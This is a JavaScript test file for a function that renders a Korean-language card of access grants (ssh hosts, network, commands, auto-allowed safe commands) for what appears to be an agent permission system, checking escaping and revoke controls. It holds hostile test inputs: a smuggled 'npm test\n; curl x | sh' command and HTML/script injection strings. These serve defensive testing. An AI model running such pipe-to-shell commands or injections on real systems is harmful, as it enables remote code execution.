import test from 'node:test';
import assert from 'node:assert/strict';
import { renderGrantsCard } from '../public/views/render-grants.js';

// WO-11c: 프로젝트 화면 "허용된 접근" 카드(순수 함수). 별칭은 가상 이름.
const grant = (extra = {}) => ({ id: 'g1', kind: 'ssh', value: 'lab-box', status: 'granted', source: 'intake', quote: null, proposedAt: 1,
  decidedAt: Date.UTC(2026, 9, 19),
  decidedBy: 'local', revokedAt: null, ...extra });
const buttons = html => [...html.matchAll(/<button[^>]*>([^<]*)<\/button>/g)].map(m => m[1]);

test('granted entries show what, when, who and where it came from, each with a revoke button; the scope note says who it applies to', () => {
  const html = renderGrantsCard([grant(), grant({ id: 'g2', kind: 'network', value: 'all', source: 'manual', decidedBy: 'public' })]);
  assert.match(html, /<strong>ssh lab-box<\/strong>/);
  assert.match(html, /허용 2026-10-19 · 이 기기에서 · 내가 적은 요구사항/);
  assert.match(html, /<strong>네트워크 전체 접속<\/strong><span class="hint">허용 2026-10-19 · 공개 주소에서 · 직접 추가/);
  assert.deepEqual(buttons(html).filter(b => b === '철회'), ['철회', '철회']);
  assert.match(html, /data-grant-revoke="g1"/);
  assert.match(html, /철회하면 다음 요청부터 빠지고 진행 중인 요청은 그대로 끝납니다/);
  assert.match(html, /리뷰·읽기 전용 에이전트에는 적용되지 않고, 앱 연결 에이전트는 앱의 권한 설정을 따릅니다/);
});

test('proposals point to the decision box, refused and revoked ones are only history without buttons, and the empty card says nothing is open', () => {
  const html = renderGrantsCard([grant({ id: 'p', status: 'proposed', decidedAt: null }), grant({ id: 'd', status: 'denied', value: 'gpu-box' }),
    grant({ id: 'r', status: 'revoked', value: 'old-box', revokedAt: Date.UTC(2026, 9, 20) })]);
  assert.match(html, /허용 여부를 정하지 않은 항목 1건/);
  assert.match(html, /data-open-decisions>결정함에서 정하기/);
  assert.match(html, /지난 기록\(2\)/);
  assert.match(html, /거부 2026-10-19/);
  assert.match(html, /철회 2026-10-20/);
  const revokable = [...html.matchAll(/data-grant-revoke="([^"]+)"/g)].map(m => m[1]);
  assert.deepEqual(revokable, [], 'only granted entries can be revoked');
  assert.match(renderGrantsCard([]), /허용된 접근이 없습니다/);
});

test('the add form is on every screen (the phone can add too), and a command grant shows the whole command', () => {
  const local = renderGrantsCard([grant()]);
  assert.match(local, /id="grant-add-form"/);
  assert.match(local, /<option value="ssh">ssh 호스트<\/option><option value="network">네트워크 전체<\/option>/);
  assert.match(local, /이 기기의 모든 네트워크 접속을 허용합니다\. ssh 대상만 제한할 수 없습니다/);
  assert.match(local, /<code>ssh -- 별칭 명령<\/code>/);
  assert.match(renderGrantsCard([]), /id="grant-add-form"/, 'local always offers adding');
  const cmd = renderGrantsCard([grant({ id: 'c1', kind: 'command', tool: 'Bash', value: 'npm test\n; curl x | sh', source: 'approval', decidedBy: 'public' })]);
  assert.match(cmd, /<strong>항상 허용 · Bash<\/strong><span class="hint">허용 2026-10-19 · 공개 주소에서 · 승인 카드의 항상 허용<\/span>/);
  assert.match(cmd, /<pre class="approval-command">npm test\n; curl x \| sh<\/pre>/);
  assert.match(cmd, /data-grant-revoke="c1"/, 'and it can be revoked');
});

test('values and errors are escaped, a folder entry never gets a revoke button, and a read error replaces the list', () => {
  const hostile = renderGrantsCard([grant({ value: '<b>x</b>', id: '"><i>' }), grant({ id: 'f', kind: 'folder', value: '/data' })]);
  assert.equal(/<b>x<\/b>|<i>/.test(hostile), false, 'escaped');
  assert.equal(hostile.includes('data-grant-revoke="f"'), false, 'folder is a reserved kind and not listed as an active access');
  const failed = renderGrantsCard([grant()], { error: '허용 기록을 읽지 못했습니다 <script>' });
  assert.match(failed, /role="status">허용 기록을 읽지 못했습니다 &lt;script&gt;/);
  assert.equal(failed.includes('ssh lab-box'), false, 'no stale list next to an error');
});

test('add form: local shows the config aliases as chips (escaped) with the grep hint; public shows no chips and says where to look', () => {
  const local = renderGrantsCard([], { aliases: ['lab-box', 'gpu-box'] });
  assert.match(local, /<button type="button" data-grant-alias="lab-box">lab-box<\/button>/);
  assert.match(local, /grep '\^Host ' ~\/\.ssh\/config/);
  assert.match(local, /HostName·User·IdentityFile/);
  assert.match(renderGrantsCard([], { aliases: [] }), /별칭을 찾지 못했습니다/);
  assert.equal(renderGrantsCard([], { aliases: ['"><b>x'] }).includes('<b>x'), false);
  const pub = renderGrantsCard([]);
  assert.equal(pub.includes('data-grant-alias'), false);
  assert.match(pub, /별칭 목록은 이 기기\(로컬 화면\)에서 볼 수 있습니다/);
});

test('the safe-command section lists the default set by group with check boxes, shows added prefixes with a remove button, and escapes them', async () => {
  const { safeView, parseSafe } = await import('../src/goals/safe-commands.js');
  const safe = safeView(parseSafe({ off: ['cat'], extra: [{ id: 'x1', value: 'make lint', addedBy: 'public' }] }));
  const html = renderGrantsCard([], { safe });
  assert.match(html, /자동 허용 명령 · 켜짐/);
  assert.match(html, /<legend>읽기·조회<\/legend>/);
  assert.match(html, /<input type="checkbox" data-safe-item="ls" checked>/);
  assert.match(html, /<input type="checkbox" data-safe-item="cat">/, 'a turned-off item is unchecked');
  assert.match(html, /<input type="checkbox" data-safe-item="find"> <code>find<\/code> <span class="hint">실측 뒤 켜짐<\/span>/);
  assert.match(html, /data-safe-item="git-log"> <code>git log<\/code> <span class="hint">저장소 설정\(pager·external diff·textconv\)이 실행 내용을 정합니다<\/span>/);
  assert.match(html, /data-safe-item="npm-test"> <code>npm test<\/code> <span class="hint">폴더의 스크립트·설정이 실행 내용을 정합니다<\/span>/);
  assert.match(html, /<code>make lint<\/code><span class="hint">공개 주소에서 추가 · 스크립트 실행: /);
  assert.match(html, /data-safe-enabled="false">자동 허용 끄기/);
  assert.match(html, /<code>make lint<\/code><span class="hint">공개 주소에서 추가 · 스크립트 실행[^<]*<\/span><\/div>/);
  assert.match(html, /<button type="button" class="quiet" data-safe-remove="x1">빼기/);
  assert.match(html, /id="safe-add-form"/);
  assert.match(html, /위험한 명령은 목록에 없고 계속 묻습니다/);
  const off = renderGrantsCard([], { safe: safeView(parseSafe({ enabled: false })) });
  assert.match(off, /자동 허용 명령 · 꺼짐/);
  assert.match(off, /data-safe-enabled="true">자동 허용 켜기/);
  assert.match(off, /data-safe-item="ls" checked disabled>/);
  assert.equal(renderGrantsCard([]).includes('safe-add-form'), false, 'no section without the data');
  const evil = renderGrantsCard([], { safe: { enabled: true, groups: [], extra: [{ id: 'e', value: '<img src=x>', addedBy: null }] } });
  assert.equal(evil.includes('<img'), false);
});
